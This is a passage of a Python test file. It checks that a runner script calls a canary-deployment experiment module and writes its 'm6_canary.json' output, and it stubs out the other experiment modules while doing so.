    assert out["summary"]["trials_measured"] == 1, out["summary"]
    assert out["inputs"]["fleet_size"] == m6.FLEET_SIZE
    assert out["inputs"]["soak_windows"] == m6.SOAK_WINDOWS


def test_m6_is_one_of_the_files_run_all_writes():
    """The experiment exists only if the runner runs it; a module nobody
    calls publishes nothing and `run_all.py --check` would never notice it
    had gone stale."""
    from scripts import run_all
    calls = []
    real, m6.full = m6.full, lambda: calls.append("m6") or {"rows": []}
    stubs = {(m1, "full"): m1.full, (m1, "unmeasured"): m1.unmeasured,
             (m2, "run"): m2.run, (m3, "run"): m3.run,
             (m4, "run"): m4.run, (m5, "run"): m5.run}
    for mod, name in stubs:
        setattr(mod, name, lambda *a, **k: {})
    m1.unmeasured = lambda out: None
    try:
        written = [n for n, _ in run_all.compute()]
    finally:
        m6.full = real
        for (mod, name), fn in stubs.items():
            setattr(mod, name, fn)
    assert "m6_canary.json" in written, (
        "run_all.compute() does not write m6_canary.json, so nothing rebuilds "
        "or checks it: %r" % (written,))
    assert calls == ["m6"], (
        "m6_canary.json was named but m6_canary.full() was never called")
